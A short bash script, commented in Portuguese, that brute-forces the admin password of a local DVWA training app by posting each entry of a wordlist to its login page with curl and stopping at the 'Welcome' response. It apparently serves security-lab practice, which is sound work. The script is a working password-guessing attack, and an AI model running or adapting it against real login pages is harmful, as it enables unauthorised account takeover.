#!/usr/bin/env bash

# Script para automação de força bruta no DVWA
# Testa todas as senhas da wordlist pass.txt para o usuário admin

for p in $(cat wordlists/pass.txt); do
  echo "Testando senha: $p"
  resp=$(curl -s -X POST "http://127.0.0.1/login.php" \
    -d "username=admin&password=$p&Login=Login" \
    -c cookies.txt -b cookies.txt)
  echo "$resp" | grep -q "Welcome" && echo "SUCCESS: $p" && exit 0
done

echo "Nenhuma senha da wordlist funcionou."
